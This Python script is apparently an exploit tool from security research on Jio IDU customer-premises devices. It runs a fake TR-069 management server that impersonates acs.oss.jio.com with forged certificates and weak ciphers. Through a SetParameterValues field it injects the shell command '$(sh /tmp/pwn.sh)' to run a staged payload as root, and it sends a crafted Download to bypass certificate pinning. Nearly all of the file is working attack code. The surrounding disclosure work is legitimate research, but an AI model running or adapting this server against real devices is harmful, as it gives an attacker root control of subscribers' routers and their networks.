#!/usr/bin/env python3
"""
fake_acs.py - bench ACS for the Jio IDU (JIDU6101 / JIDU6J11) CWMP chain.

Serving semantics live-proven on the 6J01 (the ../evidence/ run); the
6J11-proven delivery variant is the on-device s_server stream described
in ../analysis/04 - the shared CWMP session below applies to both
lineups.

Two modes:
  arm      lab CA+leaf certificate (install the lab pin bundle on the
           device first) + queue [InformResponse, SPV, Download, 204]
           -> the SPV executes the staged payload as root; the Download
              arms the kill-switch in the same session.
  exploit  self-signed certificate + queue
           [InformResponse, SPV(payload), SPV, 204]
           -> for the pristine-pinning leg; the agent must be ARMED
              (eDownload_status set by a prior transfer) or the
              handshake is rejected. Live proof: evidence/6j01/04 and evidence/6j11/04.

Implements the seven session requirements from findings/:
strict request/response matching, socket held open until the client
closes, kRSA suites enabled, single-response queue per connection.

Self-contained: no dependency on any other repository file.
"""
import argparse
import datetime as dt
import os
import socket
import ssl
import sys
import threading
import time

# --------------------------------------------------------------------------
# CWMP response builders (byte-identical to the advisory's framing)
# --------------------------------------------------------------------------
def _envelope(body):
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" '
        'xmlns:cwmp="urn:dslforum-org:cwmp-1-0" '
        'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" '
        'xmlns:xsd="http://www.w3.org/2001/XMLSchema">\n'
        '<soap:Header><cwmp:ID soap:mustUnderstand="1">1</cwmp:ID></soap:Header>\n'
        f'<soap:Body>{body}</soap:Body>\n'
        '</soap:Envelope>'
    )

def _http(xml, status="200 OK", close=False):
    body = xml.encode("utf-8")
    head = (f"HTTP/1.1 {status}\r\n"
            'Content-Type: text/xml; charset="utf-8"\r\n'
            f"Content-Length: {len(body)}\r\n"
            f"Connection: {'close' if close else 'keep-alive'}\r\n\r\n")
    return head.encode("ascii") + body

def resp_inform():
    return _http(_envelope(
        "<cwmp:InformResponse><MaxEnvelopes>1</MaxEnvelopes></cwmp:InformResponse>"))

def resp_spv(value, key):
    body = ("<cwmp:SetParameterValues>"
            "<ParameterList><ParameterValueStruct>"
            "<Name>Device.ManagementServer.Username</Name>"
            f'<Value xsi:type="xsd:string">{value}</Value>'
            "</ParameterValueStruct></ParameterList>"
            f"<ParameterKey>{key}</ParameterKey>"
            "</cwmp:SetParameterValues>")
    return _http(_envelope(body))

def resp_download(url):
    body = ("<cwmp:Download>"
            "<CommandKey>arm4</CommandKey>"
            "<FileType>1 Firmware</FileType>"
            "<FileSize>512</FileSize>"
            "<TargetFileName>f.img</TargetFileName>"
            f"<URL>{url}</URL>"
            "<Username></Username><Password></Password>"
            "<DelaySeconds>0</DelaySeconds>"
            "<SuccessURL></SuccessURL><FailureURL></FailureURL>"
            "</cwmp:Download>")
    return _http(_envelope(body))

def resp_204():
    return _http("", status="204 No Content", close=True)

# --------------------------------------------------------------------------
# Certificate generation (cryptography)
# --------------------------------------------------------------------------
from cryptography import x509
from cryptography.x509.oid import NameOID, ExtendedKeyUsageOID
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa

def _base_builder():
    now = dt.datetime.now(dt.timezone.utc)
    return (x509.CertificateBuilder()
            .not_valid_before(now - dt.timedelta(days=1))
            .not_valid_after(now + dt.timedelta(days=3))
            .add_extension(x509.SubjectAlternativeName(
                [x509.DNSName("acs.oss.jio.com")]), critical=False)
            .add_extension(x509.BasicConstraints(ca=False, path_length=None),
                           critical=True)
            .add_extension(x509.KeyUsage(
                digital_signature=True, content_commitment=False,
                key_encipherment=True, data_encipherment=False,
                key_agreement=False, key_cert_sign=False,
                crl_sign=False, encipher_only=False, decipher_only=False),
                critical=True)
            .add_extension(x509.ExtendedKeyUsage([ExtendedKeyUsageOID.SERVER_AUTH]),
                           critical=False))

def gen_selfsigned():
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "acs.oss.jio.com")])
    cert = (_base_builder()
            .subject_name(name).issuer_name(name)
            .public_key(key.public_key())
            .serial_number(x509.random_serial_number())
            .sign(key, hashes.SHA256()))
    return (cert.public_bytes(serialization.Encoding.PEM),
            key.private_bytes(serialization.Encoding.PEM,
                               serialization.PrivateFormat.TraditionalOpenSSL,
                               serialization.NoEncryption()))

# --------------------------------------------------------------------------
# The server
# --------------------------------------------------------------------------
def log(*a):
    print(f"[{dt.datetime.now().strftime('%H:%M:%S')}]", *a, flush=True)

def read_request(tls):
    """One full HTTP request: headers + Content-Length body."""
    buf = b""
    while b"\r\n\r\n" not in buf:
        chunk = tls.recv(4096)
        if not chunk:
            return None, 0
        buf += chunk
    head, _, rest = buf.partition(b"\r\n\r\n")
    clen = 0
    for line in head.split(b"\r\n"):
        if line.lower().startswith(b"content-length:"):
            clen = int(line.split(b":", 1)[1].strip())
    while len(rest) < clen:
        chunk = tls.recv(4096)
        if not chunk:
            break
        rest += chunk
    return head.split(b"\r\n")[0].decode("latin-1", "replace"), len(rest)

class FakeACS(threading.Thread):
    def __init__(self, cert_pem, key_pem, queue, port=8443):
        super().__init__(daemon=True)
        self.queue = list(queue)
        self.port = port
        tmpc = "bench_acs_cert.pem"
        tmpk = "bench_acs_key.pem"
        open(tmpc, "wb").write(cert_pem if isinstance(cert_pem, bytes)
                               else cert_pem.encode())
        open(tmpk, "wb").write(key_pem if isinstance(key_pem, bytes)
                               else key_pem.encode())
        self.ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.ctx.load_cert_chain(tmpc, tmpk)
        # The 6J01 agent offers kRSA suites only (findings/02 §3).
        self.ctx.set_ciphers("ALL:@SECLEVEL=0")
        self._srv = None
        self._stop = threading.Event()

    def run(self):
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", self.port))
        srv.listen(4)
        self._srv = srv
        log(f"fake ACS ({self.mode}) listening on 0.0.0.0:{self.port}")
        while not self._stop.is_set():
            try:
                srv.settimeout(1.0)
                conn, addr = srv.accept()
            except socket.timeout:
                continue
            except Exception:
                break
            threading.Thread(target=self._handle, args=(conn, addr),
                             daemon=True).start()

    def _handle(self, conn, addr):
        tls = None
        try:
            tls = self.ctx.wrap_socket(conn, server_side=True)
            log(f"CONN from {addr[0]}:{addr[1]} ({tls.version()})")
            tls.settimeout(60)
            for n, response in enumerate(self.queue, 1):
                reqline, bodylen = read_request(tls)
                if reqline is None:
                    log("client closed early")
                    return
                log(f"REQUEST {n}: {reqline}  body={bodylen}B")
                time.sleep(0.3)
                tls.sendall(response)
                log(f"RESPONSE {n}: {len(response)}B")
            tls.settimeout(90)
            try:
                while True:
                    if not tls.recv(4096):
                        break
            except Exception:
                pass
            log("client closed - session complete")
        except Exception as e:
            log("session error:", repr(e))
        finally:
            try:
                if tls:
                    tls.close()
            except Exception:
                pass

    def stop(self):
        self._stop.set()
        try:
            if self._srv:
                self._srv.close()
        except Exception:
            pass

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["arm", "exploit"])
    ap.add_argument("--port", type=int, default=8443)
    ap.add_argument("--spv-value", default="$(sh /tmp/pwn.sh)",
                    help="Username value for the SPV (keep it SHORT - "
                         "findings/01: long values are silently rejected)")
    ap.add_argument("--download-url", default=None,
                    help="transfer URL for the arm-mode Download "
                         "(default: http://<device>:9999/f.img is built by "
                         "the reproduction procedure; set it here for standalone use)")
    args = ap.parse_args()

    if args.mode == "arm":
        if not args.download_url:
            ap.error("arm mode needs --download-url (e.g. "
                     "http://192.168.31.1:9999/f.img)")
        if os.path.exists("bench_acs_arm_cert.pem") and os.path.exists("bench_acs_arm_key.pem"):
            pem = open("bench_acs_arm_cert.pem", "rb").read()
            key = open("bench_acs_arm_key.pem", "rb").read()
            log("arm mode: serving the lab-CA leaf from bench_acs_arm_cert.pem")
        else:
            pem, key = gen_selfsigned()
            log("arm mode: NO lab-CA leaf files found - serving SELF-SIGNED "
                "(the device pin bundle must already trust it or the agent "
                "must be armed)")
        queue = [resp_inform(),
                 resp_spv(args.spv_value, "k2"),
                 resp_download(args.download_url),
                 resp_204()]
    else:
        pem, key = gen_selfsigned()
        queue = [resp_inform(),
                 resp_spv(args.spv_value, "k2"),
                 resp_spv("$(true)", "k3"),
                 resp_204()]

    acs = FakeACS(pem, key, queue, port=args.port)
    acs.mode = args.mode
    acs.start()
    log(f"queue sizes: {[len(r) for r in queue]}; spv value: {args.spv_value!r}")
    try:
        while acs.is_alive():
            time.sleep(1)
    except KeyboardInterrupt:
        acs.stop()

if __name__ == "__main__":
    main()
